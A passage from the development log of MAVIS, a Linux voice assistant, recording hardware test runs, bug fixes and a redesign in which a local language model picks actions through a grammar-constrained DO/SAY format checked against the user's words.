`thunar --bulk-rename` and `thunar` are two launcher entries with the same binary. The exact-binary rule took the first one alphabetically.
**Fix:** among entries sharing the binary, the one whose name has the spoken word wins ("Thunar File Manager"), then the one with fewest arguments. No app names in code.
**Evidence:** **Proven** (test).

### Problem · "That's Mavis, close Bulk Rename" cancelled
It was an answer to "Shall I close Bulk Rename?" ("Yes Mavis…", misheard). The repeat rule wanted the verb first, so the gate cancelled while the planner asked again, all in the same second.
**Fix:** anything before the verb is allowed unless it holds a no ("no", "don't", "cancel", "wait"…). From the verb on, only the request's own words and fillers.
**Evidence:** **Proven** (test).

### Problem · "Close it" wasn't understood
"Close it. Close the bulk rename." only worked because of the second sentence.
**Fix:** "close it", "close this window" and similar, said outright, close the focused window, after asking. "How do I close it" is still a question. With no focused window known, MAVIS asks which app.
**Evidence:** **Proven** (test).

### Problem · The model made up the system's state
"What's since recently on my system?" (changed → since) got "there hasn't been any significant updates". "How many updates do I have?" got an offer to "check for system updates in your settings".
**Fix:**
- A short what-question with "recently" or "lately" and "system" or "computer" now goes to the Sentinel whatever the middle word was heard as.
- Rule 14 says the model knows nothing about updates, software, files or changes beyond the facts given.
- A closing "Would you like to…?" is dropped like other offers.

Pending updates ("how many updates do I have") are not something MAVIS can see yet.
**Evidence:** **Proven** for the matching (test), **measured** for the clean-up, **reasoned** for the rule.

### Seen, no change
- "Mavis" alone got "Yes?"; "can you hear me" was heard right (0.79). The rest ran on `small`, so hearing should get better once `small.en` loads.
- The window count said three (antigravity-ide, brave-browser, kitty), with no Thunar windows listed although Bulk Rename had been opened twice. Either they were closed by hand, or windows are missed; to be confirmed.
- The orb took keyboard focus about ten times and gave it back each time. Most likely each time was the user switching to it, and giving it back is what dragged them (§34).

---

## 33. Playing in any app

*2026-11-07.* "Not everyone uses Firefox… some might use Spotify for music and have Helium or another browser of choice." And: "lets not hardcode anything… Let it listen to the user and act upon it."

### Problem · "Play" was hardcoded
"Play X" always meant YouTube; "search for X" always meant Google. "Play X in <app>" only worked for apps that open web links.

### Decision
- **Sites come from config.** `[media]` holds the site "play" uses: its search link, and optionally how to read the top result's id off its results page and the link to play it. `[web]` holds the site for "search for X". The code has no site names. Without a `[media]` search link, MAVIS says so rather than guessing.
- **What an app can do comes from its launcher file.** Every MimeType is kept (`AppEntry.opens`). For "play X in <app>":
  - an app that opens web links gets the site;
  - an app that opens audio or video gets the first file in the user's Music or Videos folders (from `user-dirs.dirs`) whose name has every word of the request;
  - an app with a link type of its own (`x-scheme-handler/<name>`) gets `<name>:search:<query>`, a search inside it;
  - any other app is opened, and MAVIS says it can't search inside it.
- **The last app is remembered.** Naming an app that worked is saved (`memory/media_app`), and the next "play Y" with no app uses it. If none is saved, the default browser.
- **The planner no longer builds links.** It emits a `play` or `search` step, which `resolve_media` (in `planner.rs`, "Playing and searching") turns into actions once it knows the config and what's installed. A separate file was tried first and folded in: one file just for media felt out of place.

### Not done, by choice
- **Streaming apps:** `<name>:search:` is a convention some apps follow, not a standard. It may open the search without starting a song. **Reasoned**, untested on any app.
- **The model deciding:** the user wants MAVIS to be intelligent, not phrase-matched. Requests are still recognised by phrases ("play", "open", "close"); this change removes hardcoded names, not the phrases. Letting the model choose the action from the installed apps and open windows is the next design question.

**Evidence:** **Proven** for the matching, config reading, file search, link types and remembering (tests, with invented apps and sites). The shipped config is checked to parse.

---

## 34. Focus is handed back once

*2026-11-09.* "It drags window to previous window when I switch window or workspace."

### Problem
The fix for the focus problem of 2026-11-01 (§28) moved focus back to the user's window every time the orb had it. The orb takes focus by itself only once, when it opens. Every later time, the user got there: switching to the orb's workspace, or moving across it. Moving focus back then sent them to the window they had just left, often on another workspace. The 11-06 log shows ten hand-backs in four minutes.

### Fix
Focus is handed back at most once, within 20 seconds of the orb opening. After that, the orb having focus is left alone. MAVIS keeps describing the user's last real window as the focused one, as before.

**Evidence:** **Proven** for the rule (test). **Reasoned** from the log and the description that this is what dragged the window; to be checked on hardware.

---

## 35. The speech model that couldn't download

*2026-11-10.* The first run with `small.en` heard nothing at all.

### Problem
Every utterance failed: `STT: empty response (attempt 1/5)` … `5/5`, then "failed to get transcription". The worker's warm-up had died with `OfflineModeIsEnabled: Cannot reach …/faster-whisper-small.en`.
**Cause:** Kokoro's loader set `HF_HUB_OFFLINE=1` for the whole process once its own weights were cached (see the 2026-09 note above). `small` had been downloaded long ago; `small.en` never had been, and with the process offline it never could be. The core then asked five times per utterance for an answer that couldn't change, and the failure was a bare "Future exception was never retrieved" traceback.

### Fix
- **Offline is decided once, by the worker, for every model:** the process goes offline only when Kokoro and the configured Whisper model are both cached. Otherwise it stays online and says which models it will fetch.
- **A model already on disk is the fallback:** if the configured model can't be loaded, `small.en`, `small`, `base.en` and `base` are tried from disk only. The log says which one was used. With none, the error says to start once with the network on.
- **The core stops at the worker's error.** It logs the worker's reason once instead of retrying five times.
- The warm-up logs its failure in one line.

**Evidence:** **Proven** from the log's traceback for the cause. **Measured** with stand-in models: offline stays off while `small.en` is missing and comes on once everything is cached; with only `small` on disk, `small` loads; with nothing, the error explains. Rust tests pass.

### Also in the log
- **Sentinel notifications** at startup: four, for 168 changes since the last scan (the weekend's update), peak severity critical for the sudo configuration change. The user liked them.
- **Noise floor 0.15–0.18**, up from 0.013–0.046 on 11-05; speech peaked at 0.53, so it was still detected. Something in the room was louder, or the input gain went up.
- Focus was handed back once at startup, as intended, and the window followed kitty → Brave → kitty.

### Problem · It went quiet without saying why
"Why did it not speak?" The voice worked; MAVIS only speaks to answer, and with no transcript there was nothing to answer. The only sign was a red orb, which stayed red until something else happened.
**Fix:**
- When hearing fails, MAVIS says so, in the worker's terms. "I can't hear you yet. My speech model is still loading" while it downloads; "isn't downloaded, and I couldn't fetch it" when offline with no model; otherwise a short apology. The same line isn't repeated within a minute.
- While the model is loading, the worker answers a request at once instead of queueing it behind a download of several minutes.
- The orb's red fades back to idle after four seconds.
**Evidence:** **Proven** for the choice of line (test). **Measured** that the worker refuses at once while loading (stand-in model). The fade and the spoken line are **reasoned**; to be seen on hardware.

---

## 36. Review of 6.11–6.16

*2026-11-13.* Asked to look over everything done since 6.11 before testing again. Each problem below was found by reading the code; none had shown up on hardware yet. Each has a test unless marked otherwise.

### Would have failed the next test
- **"Open tuner" would still open nothing on this machine.** Bulk Rename shares Thunar's binary, so the near-miss rule (§31) scored both the same and gave up. A match on an app's name now beats a match on its binary only.
- **"Yes Mavis, close it" didn't confirm.** "Close" isn't a yes word, and the repeat rule (§32) wanted a word from the question after the verb. A pronoun ("it", "that", "this", "them") now stands for what was asked; "close" alone still doesn't count.
- **"Close it" while the orb had focus found no window.** None is marked focused then, though MAVIS knows the user's last window. That window is now the one closed.
- **MAVIS would have stopped starting offline.** Working out the speech model's download name imported faster-whisper, which imports huggingface_hub, which reads `HF_HUB_OFFLINE` once at import. That was before the worker had set it, so the switch did nothing (§35). The name is now worked out without the import. If huggingface_hub is already loaded anyway, it's told directly. *Measured* with stand-in models.
- **The name could fall out of Whisper's prompt.** Its prompt keeps only the last ~220 tokens. The app list (up to 600 characters) came after the "Mavis, …" phrases and could push them out. The apps now come first, capped at 450 characters. *Reasoned* from how faster-whisper trims the prompt.

### Wrong but rarer
- **"Search the web for X"** answered "I don't know how to search the web." Anything after "search" that isn't the play site or an app is now a web search.
- **"Play X on YouTube" after playing in a music app** searched in the music app. Naming the site now means a browser: the last app if it's a browser, otherwise the default browser.
- **Terminals and editors could be handed a search link.** They register link types of their own beside files, so "open kitty and play lofi" could have run `kitty kitty:search:lofi`. Only apps that register nothing but link types get one now.
- **"Mavis?"** with a question mark wasn't the name alone and went to the model. It now gets "Yes?".
- **A cut-off download** raised the HTTP library's own errors, which skipped the fallback to a model on disk. Any failure loading the configured model now tries the fallback. *Reasoned.*
- **Narration clean-up** cut a reply down to a quote whenever "Mavis" came before it ("I'm Mavis, and the song is called "Daylight"" became "Daylight"). It now applies only when the reply opens with the name. *Measured.*
- **"Open gimp and play lofi"** (not installed) said "I couldn't find an app called gimp and play lofi." It now names only the app.
- **The music-folder search** stopped reading files after 20,000 entries but kept opening folders. It now stops.

### Added while there
- **"Open youtube.com"**: a bare domain opens as a link instead of "couldn't find an app".

---

## 37. The name, once

*2026-11-14.* "I don't like how it says the user's name every time it responds. Once per session seems good, at the very start."

### Problem
Nearly every reply had the name in it: "Absolutely, Manav!", "Could be improved, Manav.", "I'm here, Manav". The fact "The user's name is Manav." sits in every prompt, and the model kept reaching for it.

### Fix
- Rule 11 tells the model not to address the user by name.
- From the second reply of a run on, the worker takes the name out wherever it only addresses the user: ", Manav" before punctuation, "Manav, …" opening a sentence, "Hi Manav". Where the name is the answer ("Your name is Manav.") it stays. A run is one worker process, so one start of MAVIS.

**Evidence:** **Measured** on nine replies of the kinds in the logs: all addresses removed, the answer to "what's my name" kept. The rule's effect on the model is **reasoned**.

---

## 38. The orb floats

*2026-11-14.* "Can we make the orb free floating? It's not exactly free floating."

### Problem
The orb was a minifb window. On niri, a window gets tiled into a column like any app: it sat on one workspace and couldn't be dragged, since Wayland doesn't let a window move itself. Switching windows could land focus on it, which is where the dragging of 11-09 (§34) started.

### Options
- **Ask the compositor to float it** (`niri msg action move-window-to-floating`, `hyprctl dispatch setfloating`, …): one command per compositor, and it would still be a window, on one workspace, able to take focus. Rejected.
- **A layer-shell overlay**, the surface bars and notifications use: above every window, on every output's workspaces, and asks for no keyboard (`KeyboardInteractivity::None`). One protocol for niri, Hyprland, Sway, KDE and the other wlroots compositors. Chosen.

### Decision
- On Wayland with the layer shell, the orb is an overlay (`smithay-client-toolkit`, its pure-Rust backend: no new system libraries). Otherwise, on GNOME or X11, it's the minifb window as before. `MAVIS_ORB=window` forces the window.
- **Placement:** near the top right by default. `MAVIS_ORB_POS=x,y` places it from the top left, now on Wayland too.
- **Dragging moves it when the button is let go.** While dragging, the pointer positions a compositor reports depend on when it applies a new position: sway reported them against where the orb started, so moving it on every step sent it off screen. Measured against the orb where the press began, the drop point is exact. It's clamped to the screen.
- Taps still count as taps; colours are premultiplied, as Wayland expects.

**Evidence:** **Measured** on Sway, headless, with a virtual mouse (wlr virtual pointer): it's no window in the tree, shows on workspace 2 after switching, a tap fires, and a drag from (740,100) to (380,340) drops the orb centred on (380,340). Transparency and the red error state rendered correctly. Not yet seen on niri.

---

## 39. The 2026-11-17 run

*2026-11-17.* The first full run with everything to 6.19. Hearing was much better: "Mavis" was heard right every time, and `small.en` loaded after a 30-second download, saying "still loading" once while it did. The rest of this section is what went wrong, and the fixes.

### Problem · It said it did things it didn't
"Sure, closing the terminal now." "Thunar is now full screen." "Switching to workspace 2." "Understood, closing the terminal", three times, after "No, not terminal". None of these was a command MAVIS knew, so each went to the model, which made the action up. Rule 14 already forbade it.
**Fix:**
- The reply clean-up recognises a claimed action and replaces the whole reply with "I can't do that yet." Three forms are recognised: a short sentence opening with a doing-verb ("closing…", "switching…"), "I've closed…", and "X is now full screen / open / on". A long how-to answer ("Opening the terminal in Linux is done with…") is left alone.
- Rule 14 says why: nothing happens unless it was carried out before the model's turn.
- **Failures are said.** A failed action stops what was being said and says "Sorry, that didn't work: <reason>". System controls now run in the executor and are waited for, instead of being handed to another task whose errors only reached the log. Before, "Volume down." was spoken even when nothing changed.

**Evidence:** **Measured**: all seven claims from the log are replaced; eight ordinary replies, including a how-to, come through. **Proven** for the failure line (test).

### Problem · "Close Thunar" was heard as "close the terminal"
Had it worked, MAVIS would have closed the terminal it runs in, and with it the session and its log.
**Fix:**
- **MAVIS never closes its own window.** At start it reads its own process tree from `/proc` (itself, its parent, theirs). A window owned by one of those processes is left out of any close: by name, by kind, or "close it". If that's the only window named, MAVIS says "That kitty window is the one I'm running in, so I won't close it."
- Closing still asks first, so a mishearing of anything else is caught at the question.

**Evidence:** **Proven** (test, including "close it" and "close kitty").

### Problem · "The terminal", "the browser"
Kitty's launcher name is just "kitty", so "the terminal" matched nothing.
**Fix:** launcher files' `GenericName` and `Categories` are kept as words ("TerminalEmulator" → "terminal emulator"; toolkit names like GTK and Qt are left out). "Open the terminal" and "close the browser" find apps by kind. With several matches, MAVIS asks "Which one: Brave or Firefox?"; for closing, only apps with open windows count.
**Evidence:** **Proven** (tests).

### Problem · It answered its own voice
It said "…Ask me what changed to hear about them." The mic picked that up, and the transcript "Ask me what change..." interrupted its next reply, which was then answered.
**Fix:** the executor keeps what MAVIS said in the last 20 seconds. A transcript heard during playback that is part of one of those sentences is ignored, and playback carries on. After playback ends nothing is filtered, so "close Thunar" in answer to "Shall I close Thunar…?" still counts.
**Evidence:** **Proven** (test with the log's sentence).

### New · Window and system controls
- **Workspaces:** "switch to workspace 2" or "go to workspace two" (niri, Sway, Hyprland). "Move this window to workspace 3" says it can't do that yet.
- **Full screen:** "full screen Thunar" or "make it full screen" (niri). The window is focused first, then the compositor's own toggle is used.
- **Levels:** "volume to 50%", "brightness to 30 percent". "Up by 20%" stays a step.
- **Radios:** Bluetooth (`bluetoothctl`, else `rfkill`) and Wi-Fi (`nmcli`, else `rfkill`).
- **The session:**
  - **Lock** (`loginctl lock-session`) runs at once.
  - **Log out** (`loginctl terminate-session`), **suspend**, **shut down** and **restart** (`systemctl`) ask first.
  - These are recognised only as the whole request, so "how do I log out of my mail" stays a question.
  - The spoken line comes before the action, since nothing is heard after.
- Each control tries the usual tools in turn and says which one is missing if none is installed.
**Evidence:** **Proven** for recognising and scoring (tests). **Not run here:** the tools themselves.

### Smaller fixes
- **Window IDs read out** ("org.kde.haruna, brave-browser"): windows are now named after their installed app (Haruna, Brave). Where two apps share a program, the one named like the window wins (Thunar File Manager, not Bulk Rename). **Proven** (test).
- **"[mavis] You are looking at…"**: a working-memory label at the start of a reply is removed. **Measured.**
- **"I want to know what changed on my system recently"** went to the model. Change questions are now also recognised after a lead-in, from the first "what". **Proven** (test).
- **Follow-ups** like "What would you like to do next…?", "What's next?" and "Is there anything else you need?" are dropped from the end of a reply. **Measured.**

### Orb · Dragging now follows the cursor
In §38 the orb moved only on release, because pointer positions during a drag mean different things on different compositors. It now uses relative pointer motion (`zwp_relative_pointer_v1`). Those are the pointer's own deltas, independent of where the compositor thinks the orb is. The orb follows the cursor like a window does. Where the protocol is missing, it falls back to moving on release. A tap that wobbled a pixel puts the orb back.
**Evidence:** **Measured** on headless Sway with a virtual mouse. Six steps into a drag from (740,100), the orb was centred at (559,219), with the cursor at (560,220). It ended at (380,340), exactly where the cursor ended. The tap still fired.

### Mic
The capture level clipped eight times ("Input at 1.18× full scale"). That's a setting on the user's side: `wpctl set-volume @DEFAULT_AUDIO_SOURCE@ 0.35`.

## 40. The model picks the command, the rules carry it out

*2026-11-17.* Rules only know the phrasings written into them. "It's way too loud", "kill the browser" and "go to my third desktop" are plain requests, but no rule matched them, so they went to the conversation model, which can't act. Since §39 that model says "I can't do that yet", which is honest, but MAVIS can do all three.

### Considered
- **More phrasings in the rules.** This never ends, and it's the scripted behaviour this project avoids.
- **Let the model write the plan** (JSON actions). That gives it a way to run things the rules never vetted. A 3.8B model's JSON is also unreliable, and the checks would be a second copy of the rules.
- **The model picks, the rules check (chosen).**

### How it works
1. The rules go first, as before. A request they know never reaches the model.
2. Nothing matched, and it sounds like a request? Then MAVIS asks the model a different question: which of these commands did the user mean?
   - **Questions skip this.** A request that opens with what, why, how, is, do, tell or explain goes straight to the reply. So does anything that isn't worded as a request ("can you", "make", "turn", "kill"…) and doesn't name something MAVIS acts on. "Something MAVIS acts on" means a word from the rules' own phrases, including stems ("loud" for "louder"), or an installed app or kind of app.
   - **The list of commands comes from the rules.** It's the first phrase of each system and session phrase list, plus templates such as "open <app>", "volume to <number> percent" and "switch to workspace <number>". Installed apps and open windows are sent with it. No app, site or phrase is written into the prompt.
   - **The model answers with one command or NONE.** It runs at temperature 0, stops at the first line, and is allowed about 24 tokens. An unfilled template ("open <app>") counts as NONE, and so does an answer that only repeats what was said.
3. The chosen command goes back through the same rules: closing, windows, undo, then actions. So the model can only pick something MAVIS already does, and "Shall I close Firefox?" or "Shall I log you out?" is still asked. If no rule takes the pick, or the answer was NONE, the original reply request is sent, so nothing is lost. Each utterance asks the model at most once.

### Costs
- **An extra model call** for requests in other words. That's the price of understanding them. Prompt length grows with the number of installed apps.
- **The reply's cached prompt is lost** whenever the chooser runs. llama.cpp reuses the prompt prefix of the previous call, and the chooser's prompt is different. A NONE answer is followed by a reply that has to read its whole system prompt again. That's why questions and small talk skip the chooser.

**Evidence:**
- **Proven** (tests):
  - Every command on the list is taken by the rules once filled in.
  - Requests in other words reach the chooser, and questions and small talk don't.
  - Cleaning the model's answer: arrows, quotes and trailing full stops are removed; NONE and unfilled templates become NONE.
  - The worker returns NONE (and the reply request) when the model fails.
- **Not run here:**
  - How often Phi-3 picks right.
  - How long the extra call takes on the user's GPU.

## 41. The 2026-11-18 run

*2026-11-18.* A five-minute run, just after a system update. The command choice from §40 ran six times. Two picks were right: "close the active window" became "close this window", and closing Timeshift was asked first. One was right but stopped by the own-window guard. Three were wrong, and two of those acted. The orb followed the cursor while dragging on niri, as on Sway. The window and app count ("3 workspaces, 5 apps") was right.

### Problem · Questions were acted on
- "Can you explain in detail about the recent changes to permission and system upgrades?" The model picked "search Firefox for recent changes…", and a YouTube search opened.
- "I want to know what is open on my workspace one." The model picked "switch to workspace 1".
- "No, what application is open on Workspace ONE?" The model picked "open About Xfce", and the app opened. It was named nowhere in the question.

There were two causes. The question check looked only at the first word, which was "No". It also took "can you…" and "I want…" as requests. And nothing checked the pick against what was said.

**Fix:**
- **Questions skip the choice:**
  - The check now looks past openers ("no", "ok", "so", "well", …).
  - "Can you tell / explain / describe" and "want to know" / "wonder" count as asking.
  - A transcript ending in "?" counts as asking, unless it opens "can / could / would / will you".
- **The pick must come from what was said:**
  - Every word of it must be one the user said, a fixed word of the commands, or the name of an app the user named or described by kind ("the browser").
  - A number counts only if a number or ordinal was said.
  - A pick that fails is ignored, and MAVIS replies instead.
- The model's prompt has examples that call for NONE: what's open on a workspace, and "can you explain".

**Evidence:**
- **Proven** (tests): all three transcripts now skip the choice, and both made-up picks are rejected. "Kill the browser" → "close firefox", "go to my second desktop" → "switch to workspace 2" and "shut time shift" → "close Timeshift" still pass.
- **Measured:**
  - A pick takes 0.75–1.15 s.
  - The reply prompt has to be read again after a pick: 0.73–0.78 s instead of 0.05 s. This happens at speech start, while the user is talking, so it isn't heard.

### Problem · "Close time shift": "Timeshift isn't open"
It was open and focused. Its window is `timeshift-gtk`, but its launcher runs `timeshift-launcher`, so neither the program nor the name matched. **Fix:** a window whose ID begins with the app's name (spaces dropped) belongs to that app. Window names in replies use the same rule, which also fixes "timeshift-gtk" being read out. **Proven** (test). **Reasoned:** that Arch's launcher file is as described.

### New · "Close whatever you just opened"
The user asked this after About Xfce opened, but the log has no such sentence. The nearest is "Close the system status zone", two minutes earlier, before anything had been opened. Either way, it's a fair request. The planner now remembers the last app it opened, and the phrase becomes "close <that app>", with the usual question first. It's also on the model's list. "Close the active window / the focused window / the current window" now matches the rules directly. **Proven** (tests).

### Problem · "What are the vision changes on my system?"
The user said "recent". The exact wording already reached the Sentinel, but the mishearing didn't. The mic was clipping at the time (1.15×, then 1.00). **Fix:** a short what-question that has "changes" or "updates" and "my system" may contain one word outside the grammar. "What changes should I make to my system?" has three, and still goes to the model. **Proven** (test).

### Open
- **"A new program that runs as root appeared: libgtop_server2."** This came in the same summary as "libgtop_server2 is no longer setuid", so the update probably moved the file. That would be reported as one move, not as a critical new root program. Waiting on the file's location before changing anything.
- **"Conf mural."** (confidence 0.55) interrupted a reply and got "I'm ready to assist." The user doesn't recall what was said.
- **The mic still clips.** `wpctl set-volume @DEFAULT_AUDIO_SOURCE@ 0.35` doesn't seem to have held.

## 42. A setuid program that moved isn't a new one

*2026-11-18.* After libgtop went from 2.41.3 to 2.41.4, MAVIS raised a critical desktop alert: "a new program that runs as root appeared: libgtop_server2". The same summary said "libgtop_server2 is no longer setuid". The Sentinel's own records show what happened. In one scan, `/usr/lib/libgtop/libgtop_server2` was gone and `/usr/lib/libgtop_server2` was new, both setuid and owned by root. `pacman -Ql libgtop` lists only the new path, so the package moved the file.

**Fix:** when a setuid or setgid file disappears from one folder and a file of the same name, mode and owner appears in another in the same scan, it's one change: a move. A move is Notable, so it's said the next time the user speaks and not raised as a desktop alert. It reads "libgtop_server2, a program with special rights, moved to another folder."
- A different name, or the same name with a different owner or mode, is still reported as new (Critical) plus gone.
- The daily integrity check still compares packaged files with what their package installed. A moved program whose content was tampered with is caught there.

**Evidence:**
- **Proven** (tests): the libgtop paths give one Notable move. A different program, or a changed owner, still gives a Critical addition.
- **Measured**: the user's `sentinel.db` rows and `pacman -Ql` output above.

## 43. The 2026-11-22 run

*2026-11-22.* The first full run since 6.21. It covered the Sentinel, volume, brightness, workspaces and Timeshift.

**Confirmed on hardware:**
- "What are the recent changes on my system?" was answered from the store.
- "Close time shift" asked "Shall I close Timeshift?", and windows were named "Timeshift", not `timeshift-gtk` (6.22).
- "Sorry, that didn't work: brightnessctl isn't installed." (6.20).
- "Turn my volume to 100%" ran by rule. "Can you turn it down to 50%?" and "Sister Workspace 2" ran through the model's pick.
- Command picks took 0.79–0.95 s.

### The mic level, twice
The run began deaf: no speech was detected at all. The capture level was 0.35, set on the advice of MAVIS's own clipping warning. The same thing happened on 2026-09-19, recorded in the problem log above.

wpctl's volume is cubic, so 0.35 is about 4% of the signal. At 0.75 every utterance arrived 1.37–1.52× over full scale, and the clipping probably cost three things:
- The "yes" to "Shall I close Timeshift?", where Whisper's filter found no speech and the question expired.
- One correct transcript, dropped at confidence 0.51.
- Lower confidence overall.

**Fix:** the warning now suggests a step down (`10%-`), not a number. No fixed level suits every mic. **Reasoned.**

### Problem · "PRSA"
While reading "…P_ECCP384SHA384.json, P_RSA3072SHA384.json…", MAVIS heard itself as "PRSA". That counted as the user speaking, so it stopped and answered "I see you're using PRSA, Manav." The echo filter compares words, and the file name is one word.

**Fix:** letters and digits only are compared. A single heard word counts as echo only if it is a piece of something read out and not a word said whole, so "stop" still stops it. **Proven** (test).

### Problem · The Sentinel's speech
- It read out file names a voice can't say. **Fix:** a list containing names with underscores or three digits in a row is given as a count.
- It said "Your system update today pulled in…" twice. **Fix:** the second update on the same day becomes "Another update today…".
- It answered "what changed", describing the latest three of 13 changes. On the next sentence it led with the others, as if they were news. **Fix:** an answer marks everything it counted as told, as the unprompted announcement already did.

**Proven** (tests), except the last, which is **Reasoned**.

### Problem · A correction run as a command
"Window manager, not the active window." The model picked "close this window", and MAVIS refused to close kitty. "Close" passed the grounding check (§41) because the commands' own words are always allowed. The real fault is that the chooser never saw the question being corrected.

**Fix:**
- Sentences with ", not " or that open "I didn't ask", "I asked", "I meant" or "not the" skip the choice.
- The chooser is told the user's previous sentence and MAVIS's reply.
- A correction example asks for NONE.

The recent turns given to the reply model now include what MAVIS said with an action ("Workspace 2."). Those came in a list and were skipped before.

**Proven** (tests) for the skip. The model's use of the last exchange isn't tested.

### Problem · Made-up facts
- "Your volume is set to a comfortable level", then "…comfortably set at 75%". The model is never told the volume; 75 was most likely the mic's level.
- "To switch to workspace 2, you can use the keyboard shortcut Ctrl+Alt+Right." There is no such shortcut, and MAVIS can switch workspaces itself.

**Fix:**
- The live facts now include speaker volume (from `wpctl get-volume`) and screen brightness (from `/sys/class/backlight`).
- Rule 17: no level, setting or number about the computer, and no shortcut, that isn't in the facts. If asked how to do something MAVIS can do, it says to just ask.

**Reasoned**; not run.

### Problem · Small misses
- **"Oh, the workspace too."** Whisper wrote "too" for "two". The model's "switch to workspace 2" was right, but the grounding check rejected it. **Fix:** right after "workspace", "to"/"too" is 2, "for" is 4 and "won" is 1, in the rules and in the check.
- **"It's too low, turn it all the way up again."** **Fix:** "all the way up", "max" and "full" mean 100. "All the way down" means 0, or 10 for brightness, so the screen never goes black.
- **"Is there something specific you'd like to do within it?"** got through the follow-up filter. Now it doesn't.

**Proven** (tests).

### Brightness without brightnessctl
systemd-logind's `SetBrightness` lets the active session set its own backlight with no root and no extra package, called through `busctl`. It's used when `brightnessctl` is missing.
- Steps are a tenth of the maximum.
- It never goes below a twentieth of the maximum.

**Reasoned**; not run here (no backlight in the sandbox).

## 44. The model understands, the code checks (DO/SAY)

*2026-11-23.* The user saw the phrases in §41–43 ("Window Manager, not the active window", "I didn't ask you to close it", "workspace too") and asked for them to go: "I want MAVIS to know and not bake it into code itself." That was the right call. Each run added another pattern for another phrasing, and each pattern was a guess about language made in code.

### What it is
- **One call.** Every sentence that isn't a stop, a confirmation answer or a Sentinel question goes to the model once. That's the call that wrote replies before; there's no separate step.
- **Two answers.** The model must write `DO <action>` or `SAY <reply>`. A llama.cpp GBNF grammar, built from the action names, allows nothing else. It can't write a half-command or an action that doesn't exist.
- **The catalogue.** `ACTIONS` in `planner.rs` lists what MAVIS can do: a name, its arguments, and a few words on what it does, such as `volume_set <0-100>: set the speaker volume in percent`. Nothing in it is a way of asking.
- **The checks.** A `DO` becomes a plan only when:
  - the action is listed;
  - its arguments fit (levels 0–100, an argument only where one is taken);
  - an app or site it names was said or described by the user, which carries over the grounding from §41;
  - and then the permission gate asks first where the risk calls for it.

  A failure is said ("Sorry, I'm not sure which one you mean."), never replaced by a guess.
- **The prompt.** The instructions say how to answer and list the actions and installed apps. They contain no examples taken from the user's speech. The static part stays at the front of the prompt, and warm-up primes that same prefix, so llama.cpp keeps reusing it.

### Removed
- `sounds_like_request` and all its word lists: openers, question words, "can you"/"I want", corrections.
- `command_menu`, the `choose_command` request, `CHOOSE_PROMPT` and its examples, `clean_command`, and `engine.choose`.
- `misheard_number` ("too" = 2) and `extreme_level` ("all the way up" = 100). The model handles these from the conversation.
- `rule_plan` on the live path. The command tables, match functions and `close_request` remain only as builders behind `open`/`close`/`fullscreen`, and inside the confirmation check, until steps 2 and 6.
- A rules fallback, should the worker fail, was considered and dropped. Speech-to-text runs in the same worker, so without it nothing is heard anyway.

### Costs
- **Simple commands are no longer instant.** "Volume up" used to skip the model; now it costs a model call. A `DO` is about 5 tokens, so it costs mostly the prompt processing.
- **Grammar-constrained sampling** costs some generation speed in llama-cpp-python. Not measured yet.
- **Wrong picks that pass the checks** ("volume" for "brightness") aren't caught. Undo and self-learning (step 4) are the answer, not new phrase lists.

**Evidence:**
- **Proven** (tests):
  - The grammar compiles in llama-cpp-python 0.3.38.
  - The engine returns a `DO` untouched and cleans a `SAY`.
  - The worker sends a `DO` as a command, with the actions and apps in the system prompt.
  - The planner turns `DO`s into plans and rejects unknown actions, wrong arguments, levels over 100 and apps nobody named.
  - Session actions are said before they run.
- **Not run:** the model's own choices. No model can be downloaded here. The next hardware run measures how many were right and how long they took.

## 45. The 2026-11-24 run: DO/SAY on Phi-3

*2026-11-24.* The first run of §44. The first attempt heard nothing: the mic was too quiet again, after a Timeshift rollback, and MAVIS didn't say so. The second run had 14 sentences, and Phi-3-mini answered DO or SAY for 9 of them.

| Said | Model answered | Right? |
|---|---|---|
| "Mavis, are you online?" | `DO workspace 2.` | No: a question |
| "What's my volume at?" | `SAY Volume is set to 100%.` | Yes, with the real level from §43 |
| "Can you turn it down to 80%?" | `SAY Turn the volume down to 80%.` | No: it described the action instead of taking it |
| "It's still on 100%, it's not down to 80%." | `DO volume_down 20` | The intent was right, but the argument was made up, so it was rejected |
| "How would you turn the volume down to 80%?" | `DO volume_set <80>` | The intent was right, but the brackets made it unreadable |
| "Can you turn my volume down to 80%?" | `DO volume_set <80>` | The same |
| "Can you open Thunar?" | `DO workspace 2. SAY "Thunar is now open in workspace 2."` | No: garbage that only checks turned into a harmless "Which workspace number?" |
| "I want you to open Thunar File Manager." | `DO workspace 2` | **No, and it ran:** the workspace switched |
| "What is my active window?" | `SAY Your active window is kitty…` | Yes |

So 3 of 9 were right, 3 had the right intent in the wrong form, and 3 were wrong; one of the wrong ones acted. The checks caught every malformed action and the made-up argument, but nothing could catch a well-formed wrong choice (`workspace 2`). Replies took 0.8–1.9 s, with the first token after 0.46–0.98 s.

**Fixes:**
- **Arguments are held to their kind by the grammar, not just checked afterwards.** A level is 0–100, a workspace is a number, an app is one of the installed or open apps, and a website is a domain. `volume_set <80>`, `volume_down 20` and `workspace 2. SAY …` can no longer be written. For "open Thunar", `open Thunar` is now one of the few things that fits. `open` no longer takes websites; `open_website` does. **Proven:** the grammar compiles in llama.cpp, with and without apps.
- **The core reads `<80>` as 80 and drops a trailing full stop,** in case a model still writes the menu's form. **Proven** (test).
- **Temperature for answers that can act is 0.4,** down from 0.7, so a choice is less of a dice roll. **Reasoned.**
- **The instructions** now say questions get SAY even when they mention something an action could change, and that a request an action does gets DO, never a description. There are still no examples copied from logs. **Reasoned.**
- **Qwen's chat format is supported.** Phi-3 is the likely limit. Its wrong picks came out of nowhere: "are you online?" became a workspace switch. Qwen2.5-3B-Instruct is about the same size and does better at tool choice, but that's reported, not measured here; the next run compares the two on the same sentences.
- **MAVIS now says when it can't hear you.** Bursts of sound above the room but under the speech threshold, four within 30 s with no speech detected, get one spoken line: "I can hear sound, but it's too quiet for me to make out words. Your microphone level may be too low." **Proven** (simulated audio).
- **Sentinel:** packages are described by what they ended up as. Friday's update had installed and removed dux-shell and dux-gop twice each, so they were named four times; now they aren't named at all. **Proven** (test).

**Still open:**
- The mic at 0.6 still clipped (1.31–1.41×). 0.5 is the next step.
- "Date on Friday." was correctly taken as MAVIS's own voice, and playback carried on (the §43 fix).

## 46. No phrase lists left

*2026-11-24.* The user saw a test line naming a real song and asked: "Can we remove every lines like those and prompts that are still present? I want MAVIS to understand and execute and not follow a script." §44 had left four phrase-based parts for later. Removing them, and the matchers they used, finishes step 6 of Phase 8.6.

### What the model now decides, as actions
- **Answers to "Shall I…?"**
